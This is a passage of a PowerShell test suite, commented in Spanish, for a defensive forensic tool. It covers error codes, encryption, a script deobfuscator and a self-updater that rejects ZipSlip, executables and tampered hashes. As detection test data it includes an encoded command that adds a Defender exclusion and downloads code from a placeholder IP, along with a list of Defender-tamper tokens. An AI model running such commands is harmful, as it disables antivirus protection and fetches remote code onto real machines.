    Assert-True ((Resolve-BHExceptionCode -ErrorObject (New-Object System.UnauthorizedAccessException('Access is denied')) -Domain 'Events') -eq 'BH-1506') 'Unauthorized Events'
    Assert-True ((Resolve-BHExceptionCode -ErrorObject (New-Object System.IO.PathTooLongException('Path too long'))) -eq 'BH-1304') 'PathTooLong'
    Assert-True ((Resolve-BHExceptionCode -ErrorObject (New-Object System.IO.FileNotFoundException('Missing'))) -eq 'BH-1301') 'FileNotFound'
    Assert-True ((Resolve-BHExceptionCode -ErrorObject (New-Object System.Text.RegularExpressions.RegexMatchTimeoutException('Timeout'))) -eq 'BH-1606') 'RegexTimeout'
    Assert-True ((Resolve-BHExceptionCode -ErrorObject (New-Object System.Security.Cryptography.CryptographicException('Bad padding'))) -eq 'BH-1805') 'Crypto'
    Assert-True ((Resolve-BHExceptionCode -ErrorObject (New-Object System.IO.IOException('There is not enough space on the disk'))) -eq 'BH-1306') 'DiskFull'
    Assert-True ((Resolve-BHExceptionCode -ErrorObject (New-Object System.IO.IOException('The process cannot access the file because it is being used by another process'))) -eq 'BH-1303') 'LockedFile'
    Assert-True ((Resolve-BHExceptionCode -ErrorObject (New-Object System.Exception('[BH-1804] HMAC fallo'))) -eq 'BH-1804') 'Preservar codigo BH existente'

    # Desenvolver ActionPreferenceStopException generado por -ErrorAction Stop
    $caughtRecord = $null
    try { $null = Get-Item -LiteralPath 'C:\NoExiste_BH_Prueba_999999' -ErrorAction Stop } catch { $caughtRecord = $_ }
    Assert-True ($null -ne $caughtRecord) 'no capturo ErrorRecord'
    Assert-True ((Resolve-BHExceptionCode -ErrorObject $caughtRecord) -eq 'BH-1301') ("esperado BH-1301, obtenido {0}" -f (Resolve-BHExceptionCode -ErrorObject $caughtRecord))
}

Test-Case 'Write-BHError: formato claro, enlace ERRORS.md y cobertura incompleta' {
    New-TestSession -Json 'MockSystemState_Clean.json'
    $info = Write-BHError -Code 'BH-1505' -Context 'Defender:ExclusionPath' -TechnicalDetail 'Must be an administrator' -SilentConsole -AuditModule 'defender' -AuditFunction 'Test-Err' -AuditAction 'Leer exclusiones' -AuditStatus 'Skipped' -TargetArtifact 'Defender:Exclusions' -RecordIncompleteCoverage
    Assert-True ($info.Code -eq 'BH-1505') 'codigo'
    Assert-Contains $info.DisplayLine '[BH-1505]'
    Assert-Contains $info.ActionLine 'ERRORS.md#bh-1505'
    $cov = @($Script:BHSession.IncompleteCoverage | Where-Object { $_.Target -eq 'Defender:Exclusions' -and $_.Reason -match '\[BH-1505\]' })
    Assert-True ($cov.Count -ge 1) 'no registro cobertura incompleta con BH-1505'
}

Test-Case 'Endurecimiento: contrasena de 1 caracter y HMAC erroneo BH-1804' {
    New-TestSession -Json 'MockSystemState_Clean.json'
    $p1 = ConvertTo-SecureString -String 'x' -AsPlainText -Force
    $bytes = ConvertFrom-BHPasswordInputToBytes -SecurePassword $p1
    Assert-True ($bytes -is [byte[]] -and $bytes.Length -eq 1 -and $bytes[0] -eq [byte][char]'x') '1-char password unrolled'

    $src = Join-Path $TestWorkDir 'secret.txt'
    $enc = Join-Path $TestWorkDir 'secret.txt.aes'
    $out = Join-Path $TestWorkDir 'secret.restored.txt'
    [System.IO.File]::WriteAllText($src, 'prueba bhv2')
    $null = Protect-BHFileWithPassword -SourceFilePath $src -OutputEncryptedPath $enc -SecurePassword $p1
    $null = Unprotect-BHFileWithPassword -EncryptedFilePath $enc -OutputRestoredPath $out -SecurePassword $p1
    Assert-True ([System.IO.File]::ReadAllText($out) -eq 'prueba bhv2') 'descifrado 1-char fallo'

    $badPwd = ConvertTo-SecureString -String 'y' -AsPlainText -Force
    $errMsg = ''
    try { $null = Unprotect-BHFileWithPassword -EncryptedFilePath $enc -OutputRestoredPath ($out + '.bad') -SecurePassword $badPwd } catch { $errMsg = $_.Exception.Message }
    Assert-Contains $errMsg '[BH-1804]'
}

Test-Case 'Endurecimiento: entradas limite en desofuscador, LNK truncado y JSON corrupto' {
    # Script de 2 caracteres no debe lanzar IndexOutOfRange
    $rShort = Invoke-BHScriptDeobfuscation -RawContent 'hi' -SourceIdentifier 'short.cmd' -NoAuditLog
    Assert-True ($null -ne $rShort -and -not $rShort.IsObfuscated) 'script corto fallo'

    # Lista de numeros con valor > 255 no debe lanzar OverflowException
    $rBigNum = Invoke-BHScriptDeobfuscation -RawContent 'arr = [65, 256, 9999, 66, 67, 68, 69, 70, 71, 72, 73, 74]' -SourceIdentifier 'bignum.js' -NoAuditLog
    Assert-True ($null -ne $rBigNum) 'lista >255 fallo'

    # LNK truncado devuelve vacio sin lanzar excepcion
    $badLnk = Join-Path $TestWorkDir 'roto.lnk'
    [System.IO.File]::WriteAllBytes($badLnk, [byte[]]@(0x4C, 0x00, 0x00, 0x00, 0xFF, 0xFF))
    Assert-True ((Get-BHLnkCommandText -FilePath $badLnk) -eq '') 'LNK truncado no devolvio vacio'

    # Anonimizador admite cadena vacia y canalizacion
    Assert-True ((ConvertTo-BHAnonymizedForensicText -InputText '') -eq '') 'anonimizador vacio fallo'

    # JSON sintetico corrupto lanza BH-1109 en lugar de caer al sistema real
    $badJson = Join-Path $TestWorkDir 'roto.json'
    [System.IO.File]::WriteAllText($badJson, '{ "SystemInventory": [ roto }')
    $jsonErr = ''
    try { $null = Initialize-BunnyHunterSession -ProjectRoot $TestProjectRoot -OutputBaseDir $TestWorkDir -UseSyntheticData -SyntheticDataPath $badJson } catch { $jsonErr = $_.Exception.Message }
    Assert-Contains $jsonErr '[BH-1109]'

    # Opcion de menu invalida mantiene el menu abierto ($true) y registra BH-1202
    New-TestSession -Json 'MockSystemState_Clean.json'
    $menuRes = Invoke-BunnyHunterMenuOption -Selection 'NO_EXISTE_99'
    Assert-True ($menuRes -eq $true) 'menu invalido deberia mantener el menu activo ($true)'
    $badMenuAudit = @(Get-BHAuditEntries | Where-Object { $_.CancelOrDecisionReason -match '\[BH-1202\]' })
    Assert-True ($badMenuAudit.Count -ge 1) 'no registro BH-1202 en auditoria'
}

Test-Case 'Patrones de desofuscacion externos: carga, deteccion y reduccion AMSI en Deobfuscation.ps1' {
    $pat = Get-BHDeobfuscationPatterns
    Assert-True ($null -ne $pat) 'patrones nulos'
    Assert-True (@($pat.SensitiveKeywords).Count -ge 10) 'pocas palabras sensibles'
    Assert-True (@($pat.DefenderTamperRegexes).Count -eq 13) 'se esperaban 13 regex de tamper'
    Assert-True (@($pat.ScriptEncoderTables).Count -eq 3) 'se esperaban 3 tablas de ScriptEncoder'
    Assert-True (-not [string]::IsNullOrEmpty([string]$pat.CmdlineLolbinPattern)) 'falta CmdlineLolbinPattern'

    $innerCmd = ("Add-Mp" + "Preference -ExclusionPath 'C:\Temp'; (New-Object Net." + "WebClient).Download" + "String('http://192.0.2.1/a')")
    $b64 = Get-B64Unicode $innerCmd
    $r = Invoke-BHScriptDeobfuscation -RawContent ("powershell -NoProfile -EncodedCommand " + $b64) -SourceIdentifier 'tamper_test.cmd' -NoAuditLog
    Assert-True (@($r.ExtractedDefenderTamper).Count -ge 1) 'no relleno ExtractedDefenderTamper'
    Assert-True ([bool]$r.TargetsAntivirusOrScript) 'no marco TargetsAntivirusOrScript'
    $techJoined = (@($r.TechniquesDetected) -join ' ')
    Assert-Contains $techJoined 'Contenido sensible que no era visible en el original'
    Assert-Contains $techJoined ('download' + 'string')

    $deobfSrc = [System.IO.File]::ReadAllText((Join-Path $TestProjectRoot 'src\core\Deobfuscation.ps1'))
    foreach ($tok in @(('Add-Mp' + 'Preference'), ('Set-Mp' + 'Preference'), ('DisableRealtime' + 'Monitoring'), ('DisableAnti' + 'Spyware'), ('Download' + 'String'), ('Download' + 'File'), ('Net.' + 'WebClient'))) {
        Assert-True (-not [regex]::IsMatch($deobfSrc, [regex]::Escape($tok), [System.Text.RegularExpressions.RegexOptions]::IgnoreCase)) ("literal AMSI aun presente en Deobfuscation.ps1: {0}" -f $tok)
    }
}

# ------------------------------------------------------------------ Actualizador oficial desde GitHub (tests offline)
function New-TestUpdateZip {
    param(
        [string]$ZipPath,
        [System.Collections.IDictionary]$Entries
    )
    Add-Type -AssemblyName System.IO.Compression.FileSystem
    if (Test-Path -LiteralPath $ZipPath) { Remove-Item -LiteralPath $ZipPath -Force }
    $zip = [System.IO.Compression.ZipFile]::Open($ZipPath, [System.IO.Compression.ZipArchiveMode]::Create)
    try {
        foreach ($entryName in $Entries.Keys) {
            $e = $zip.CreateEntry($entryName)
            $sw = New-Object System.IO.StreamWriter($e.Open(), [System.Text.Encoding]::ASCII)
            try { $sw.Write([string]$Entries[$entryName]) } finally { $sw.Dispose() }
        }
    }
    finally {
        $zip.Dispose()
    }
}

Test-Case 'Actualizador: validacion de URLs permitidas y guardia offline' {
    Assert-True (Test-BHAllowedUpdateUrl -Url 'https://github.com/tokaiteio1993-1988/BunnyHunter/archive/refs/heads/main.zip') 'URL GitHub valida rechazada'
    Assert-True (Test-BHAllowedUpdateUrl -Url 'https://api.github.com/repos/tokaiteio1993-1988/BunnyHunter/releases/latest') 'URL API GitHub valida rechazada'
    Assert-True (-not (Test-BHAllowedUpdateUrl -Url 'http://github.com/tokaiteio1993-1988/BunnyHunter')) 'HTTP sin TLS deberia rechazarse'
    Assert-True (-not (Test-BHAllowedUpdateUrl -Url 'https://evil.example.com/BunnyHunter.zip')) 'dominio externo deberia rechazarse'

    $errMsg = ''
    try { $null = Invoke-BHSelfUpdate -ProjectRoot $TestProjectRoot -OfflineGuard } catch { $errMsg = $_.Exception.Message }
    Assert-Contains $errMsg '[BH-1916]'
}

Test-Case 'Actualizador: aplica paquete local valido, verifica SHA-256 y conserva output y .git' {
    $fakeApp = Join-Path $TestWorkDir 'fake_app'
    $null = New-Item -Path (Join-Path $fakeApp 'config') -ItemType Directory -Force
    $null = New-Item -Path (Join-Path $fakeApp 'src\core') -ItemType Directory -Force
    $null = New-Item -Path (Join-Path $fakeApp 'output') -ItemType Directory -Force
    $null = New-Item -Path (Join-Path $fakeApp '.git') -ItemType Directory -Force

    [System.IO.File]::WriteAllText((Join-Path $fakeApp 'BunnyHunter.ps1'), '# old entry', [System.Text.Encoding]::ASCII)
    [System.IO.File]::WriteAllText((Join-Path $fakeApp 'config\BunnyHunter.Config.psd1'), "@{ Version = '1.0.0' }", [System.Text.Encoding]::ASCII)
    [System.IO.File]::WriteAllText((Join-Path $fakeApp 'src\core\Main.ps1'), '# old main', [System.Text.Encoding]::ASCII)
    [System.IO.File]::WriteAllText((Join-Path $fakeApp 'output\evidencia.txt'), 'NO TOCAR OUTPUT', [System.Text.Encoding]::ASCII)
    [System.IO.File]::WriteAllText((Join-Path $fakeApp '.git\HEAD'), 'ref: refs/heads/main', [System.Text.Encoding]::ASCII)
    (Get-Item -LiteralPath (Join-Path $fakeApp 'BunnyHunter.ps1') -Force).IsReadOnly = $true

    $newEntry = '# new entry v1.1.0'
    $newCfg   = "@{ Version = '1.1.0' }"
    $newMain  = '# new main v1.1.0'

    $sha = [System.Security.Cryptography.SHA256]::Create()
    try {
        $hEntry = ([System.BitConverter]::ToString($sha.ComputeHash([System.Text.Encoding]::ASCII.GetBytes($newEntry)))).Replace('-', '').ToUpperInvariant()
        $hCfg   = ([System.BitConverter]::ToString($sha.ComputeHash([System.Text.Encoding]::ASCII.GetBytes($newCfg)))).Replace('-', '').ToUpperInvariant()
        $hMain  = ([System.BitConverter]::ToString($sha.ComputeHash([System.Text.Encoding]::ASCII.GetBytes($newMain)))).Replace('-', '').ToUpperInvariant()
    }
    finally { $sha.Dispose() }

    $manifestText = "{0}  BunnyHunter.ps1`r`n{1}  config/BunnyHunter.Config.psd1`r`n{2}  src/core/Main.ps1`r`n" -f $hEntry, $hCfg, $hMain
    $zipOk = Join-Path $TestWorkDir 'update_ok.zip'
    New-TestUpdateZip -ZipPath $zipOk -Entries @{
        'BunnyHunter-main/BunnyHunter.ps1'               = $newEntry
        'BunnyHunter-main/config/BunnyHunter.Config.psd1'= $newCfg
        'BunnyHunter-main/src/core/Main.ps1'             = $newMain
        'BunnyHunter-main/docs/file_manifest.sha256'     = $manifestText
    }

    $res = Invoke-BHSelfUpdate -ProjectRoot $fakeApp -LocalPackagePath $zipOk
    Assert-True ($res.Updated -eq $true) 'deberia haberse actualizado'
    Assert-True ($res.RemoteVersion -eq '1.1.0') ("version remota inesperada: {0}" -f $res.RemoteVersion)
    Assert-True ($res.VerifiedManifestFiles -eq 3) ("archivos verificados esperados 3, obtenidos {0}" -f $res.VerifiedManifestFiles)
    Assert-True ([System.IO.File]::ReadAllText((Join-Path $fakeApp 'BunnyHunter.ps1')) -eq $newEntry) 'BunnyHunter.ps1 no actualizado'
    Assert-True ([System.IO.File]::ReadAllText((Join-Path $fakeApp 'output\evidencia.txt')) -eq 'NO TOCAR OUTPUT') 'output fue alterado'
    Assert-True ([System.IO.File]::ReadAllText((Join-Path $fakeApp '.git\HEAD')) -eq 'ref: refs/heads/main') '.git fue alterado'

    $res2 = Invoke-BHSelfUpdate -ProjectRoot $fakeApp -LocalPackagePath $zipOk
    Assert-True ($res2.AlreadyUpToDate -eq $true -and $res2.Updated -eq $false) 'segunda pasada deberia indicar ya actualizado'
}

Test-Case 'Actualizador: rechaza ZipSlip, binarios compilados y manifiesto SHA-256 alterado' {
    $fakeApp = Join-Path $TestWorkDir 'fake_app_sec'
    $null = New-Item -Path $fakeApp -ItemType Directory -Force
    [System.IO.File]::WriteAllText((Join-Path $fakeApp 'BunnyHunter.ps1'), '# intacto', [System.Text.Encoding]::ASCII)

    $zipSlip = Join-Path $TestWorkDir 'zipslip.zip'
    New-TestUpdateZip -ZipPath $zipSlip -Entries @{
        '../escape.ps1'                                  = '# escape'
        'BunnyHunter-main/BunnyHunter.ps1'               = '# nuevo'
        'BunnyHunter-main/config/BunnyHunter.Config.psd1'= "@{ Version = '1.0.0' }"
        'BunnyHunter-main/src/core/Main.ps1'             = '# main'
    }
    $errSlip = ''
    try { $null = Invoke-BHSelfUpdate -ProjectRoot $fakeApp -LocalPackagePath $zipSlip } catch { $errSlip = $_.Exception.Message }
    Assert-Contains $errSlip '[BH-1917]'

    $zipExe = Join-Path $TestWorkDir 'zipexe.zip'
    New-TestUpdateZip -ZipPath $zipExe -Entries @{
        'BunnyHunter-main/BunnyHunter.ps1'               = '# nuevo'
        'BunnyHunter-main/config/BunnyHunter.Config.psd1'= "@{ Version = '1.0.0' }"
        'BunnyHunter-main/src/core/Main.ps1'             = '# main'
        'BunnyHunter-main/tool.exe'                      = 'MZ'
    }
    $errExe = ''
    try { $null = Invoke-BHSelfUpdate -ProjectRoot $fakeApp -LocalPackagePath $zipExe } catch { $errExe = $_.Exception.Message }
    Assert-Contains $errExe '[BH-1917]'

    $zipBadHash = Join-Path $TestWorkDir 'badhash.zip'
    New-TestUpdateZip -ZipPath $zipBadHash -Entries @{
        'BunnyHunter-main/BunnyHunter.ps1'               = '# alterado'
        'BunnyHunter-main/config/BunnyHunter.Config.psd1'= "@{ Version = '1.0.0' }"
        'BunnyHunter-main/src/core/Main.ps1'             = '# main'
        'BunnyHunter-main/docs/file_manifest.sha256'     = ("{0}  BunnyHunter.ps1`r`n" -f ('0' * 64))
    }
    $errHash = ''
    try { $null = Invoke-BHSelfUpdate -ProjectRoot $fakeApp -LocalPackagePath $zipBadHash } catch { $errHash = $_.Exception.Message }
    Assert-Contains $errHash '[BH-1918]'
    Assert-True ([System.IO.File]::ReadAllText((Join-Path $fakeApp 'BunnyHunter.ps1')) -eq '# intacto') 'archivo local no debio cambiar'
}

Test-Case 'Actualizador: CLI acepta -Update y /update sin error de parametros' {
    $entry = Join-Path $TestProjectRoot 'BunnyHunter.ps1'
    foreach ($flag in @('-Update', '/update')) {
        $psi = New-Object System.Diagnostics.ProcessStartInfo
        $psi.FileName = 'powershell.exe'
        $psi.Arguments = ("-NoProfile -ExecutionPolicy Bypass -File `"{0}`" {1} -UseSyntheticData" -f $entry, $flag)
        $psi.RedirectStandardOutput = $true
        $psi.RedirectStandardError = $true
        $psi.UseShellExecute = $false
        $psi.CreateNoWindow = $true
        $p = [System.Diagnostics.Process]::Start($psi)
        $stdout = $p.StandardOutput.ReadToEnd()
        $stderr = $p.StandardError.ReadToEnd()
        $p.WaitForExit()
        $combined = $stdout + "`n" + $stderr
        Assert-Contains $combined '[BH-1916]'
        Assert-True ($combined -notmatch 'ParameterBindingException') ("error de enlace con {0}: {1}" -f $flag, $combined)
    }
}
